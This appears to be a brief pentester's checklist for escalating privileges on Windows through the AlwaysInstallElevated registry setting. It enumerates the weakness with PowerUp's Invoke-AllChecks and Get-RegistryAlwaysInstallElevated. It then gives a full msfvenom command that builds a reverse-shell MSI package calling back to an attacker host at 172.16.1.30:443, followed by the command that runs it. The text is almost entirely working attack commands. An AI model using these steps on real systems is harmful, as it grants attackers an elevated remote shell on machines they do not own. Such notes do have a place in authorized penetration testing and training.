- [ ] `https://juggernaut-sec.com/alwaysinstallelevated/?source=post_page-----7801f6a02620------------------------------------------`
- [ ] `. .\PowerUp.ps1`
- [ ] `Invoke-AllChecks`
	Check         : AlwaysInstallElevated Registry Key
	AbuseFunction : Write-UserAddMSI
- [ ] `Get-RegistryAlwaysInstallElevated`
- [ ] `msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.1.30 LPORT=443 -a x64 --platform Windows -f msi -o evil.msi`
- [ ] `./evil.msi`
